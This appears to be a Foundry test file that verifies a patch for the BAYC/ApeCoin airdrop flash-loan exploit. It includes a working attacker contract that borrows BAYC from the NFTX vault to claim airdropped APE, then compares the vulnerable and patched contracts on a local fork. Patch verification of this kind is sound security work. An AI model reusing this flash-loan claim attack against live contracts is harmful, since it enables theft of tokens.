// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the BAYC / ApeCoin airdrop flash-loan claim.
//
// The fix (patch/fix.diff): AirdropGrapesToken.claimTokens() starts with
// `require(msg.sender == tx.origin, "Claimer must be an EOA")`. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain contract's exact compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-05-Bayc_apecoin_exp --match-path test/Bayc_apecoin_patch.sol -vv

interface IBAYCp {
    function transferFrom(address from, address to, uint256 tokenId) external;
    function setApprovalForAll(address operator, bool approved) external;
    function balanceOf(address owner) external view returns (uint256);
    function ownerOf(uint256 tokenId) external view returns (address);
}

interface INFTXVaultP {
    function approve(address spender, uint256 amount) external returns (bool);
    function flashLoan(address receiver, address token, uint256 amount, bytes calldata data) external returns (bool);
    function redeem(uint256 amount, uint256[] calldata specificIds) external returns (uint256[] memory);
    function mint(uint256[] calldata tokenIds, uint256[] calldata amounts) external returns (uint256);
}

interface IAirdropP {
    function claimTokens() external;
    function alphaClaimed(uint256 tokenId) external view returns (bool);
    function ALPHA_DISTRIBUTION_AMOUNT() external view returns (uint256);
}

interface IERC20p {
    function balanceOf(address) external view returns (uint256);
}

IBAYCp constant BAYC = IBAYCp(0xBC4CA0EdA7647A8aB7C2061c2E118A18a936f13D);
INFTXVaultP constant VAULT = INFTXVaultP(0xEA47B64e1BFCCb773A0420247C0aa0a3C1D2E5C5);
IAirdropP constant AIRDROP = IAirdropP(0x025C6da5BD0e6A5dd1350fda9e3B6a614B205a1F);
IERC20p constant APE = IERC20p(0x4d224452801ACEd8B2F0aebE155379bb5D594381);
address constant HOLDER = 0x6703741e913a30D6604481472b6d81F3da45e6E8; // owner of BAYC #1060
uint256 constant SEED_ID = 1060;

/// The DeFiHackLabs attack from test/Bayc_apecoin_exp.sol, moved into its own contract so
/// it can run against both versions (same calls, same amounts).
contract BaycApecoinAttacker {
    bytes32 private constant CALLBACK_SUCCESS = keccak256("ERC3156FlashBorrower.onFlashLoan");

    function attack() external {
        VAULT.approve(address(VAULT), type(uint256).max);
        VAULT.flashLoan(address(this), address(VAULT), 5_200_000_000_000_000_000, "");
    }

    function onFlashLoan(address, address, uint256, uint256, bytes memory) external returns (bytes32) {
        uint256[] memory blank = new uint256[](0);
        uint256[] memory redeemed = VAULT.redeem(5, blank);
        AIRDROP.claimTokens();
        BAYC.setApprovalForAll(address(VAULT), true);
        uint256[] memory nfts = new uint256[](6);
        for (uint256 i; i < 5; ++i) nfts[i] = redeemed[i];
        nfts[5] = SEED_ID;
        VAULT.mint(nfts, blank);
        VAULT.approve(address(VAULT), type(uint256).max);
        return CALLBACK_SUCCESS;
    }

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }
}

contract BaycApecoinPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x025c6da5bd0e6a5dd1350fda9e3b6a614b205a1f.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 14_403_948);
        vm.label(address(AIRDROP), "AirdropGrapesToken");
        vm.label(address(VAULT), "NFTXVault");
    }

    function _applyPatch() internal {
        vm.etch(address(AIRDROP), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Deploy the attacker and seed it with BAYC #1060, as the PoC does (pranked holder).
    function _setupAttacker() internal returns (BaycApecoinAttacker attacker) {
        attacker = new BaycApecoinAttacker();
        vm.prank(HOLDER);
        BAYC.transferFrom(HOLDER, address(attacker), SEED_ID);
    }

    /// Control: on the original code the attacker walks away with 60,564 APE.
    function test_vulnerable_flashLoanClaimStealsApe() public {
        BaycApecoinAttacker attacker = _setupAttacker();
        uint256 airdropBefore = APE.balanceOf(address(AIRDROP));
        vm.prank(HOLDER, HOLDER);
        attacker.attack();
        emit log_named_decimal_uint("vulnerable: attacker APE", APE.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: airdrop APE lost", airdropBefore - APE.balanceOf(address(AIRDROP)), 18);
        assertEq(APE.balanceOf(address(attacker)), 60_564 ether, "vulnerable airdrop pays 6 x 10,094 APE");
        assertEq(BAYC.balanceOf(address(attacker)), 0, "the BAYC went back to the vault");
    }

    /// Patched: the same attack reverts inside the flash-loan callback; nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        BaycApecoinAttacker attacker = _setupAttacker();
        uint256 airdropBefore = APE.balanceOf(address(AIRDROP));
        uint256 vaultBaycBefore = BAYC.balanceOf(address(VAULT));

        vm.prank(HOLDER, HOLDER); // tx.origin = the attacker EOA, as in the real tx
        vm.expectRevert(bytes("Claimer must be an EOA"));
        attacker.attack();

        emit log_named_decimal_uint("patched: attacker APE", APE.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: airdrop APE", APE.balanceOf(address(AIRDROP)), 18);
        emit log_named_uint("patched: BAYC in the vault", BAYC.balanceOf(address(VAULT)));
        assertEq(APE.balanceOf(address(attacker)), 0, "attacker gets no APE");
        assertEq(APE.balanceOf(address(AIRDROP)), airdropBefore, "airdrop keeps its APE");
        assertEq(BAYC.balanceOf(address(VAULT)), vaultBaycBefore, "vault keeps its BAYC");
        assertEq(BAYC.ownerOf(SEED_ID), address(attacker), "only the seed BAYC sits in the attacker");
    }

    /// Patched: an ordinary holder claiming from its own account still gets its allocation,
    /// and the per-token claim flag is still set. (BAYC is the airdrop's `alpha` collection.)
    function test_patched_holderClaimStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        vm.prank(HOLDER);
        BAYC.transferFrom(HOLDER, alice, SEED_ID);
        assertFalse(AIRDROP.alphaClaimed(SEED_ID), "#1060 not claimed yet");

        uint256 perBayc = AIRDROP.ALPHA_DISTRIBUTION_AMOUNT();
        vm.prank(alice, alice);
        AIRDROP.claimTokens();

        emit log_named_decimal_uint("patched: alice claimed APE", APE.balanceOf(alice), 18);
        assertEq(perBayc, 10_094 ether);
        assertEq(APE.balanceOf(alice), perBayc, "one BAYC pays 10,094 APE");
        assertTrue(AIRDROP.alphaClaimed(SEED_ID), "#1060 marked claimed");
    }
}
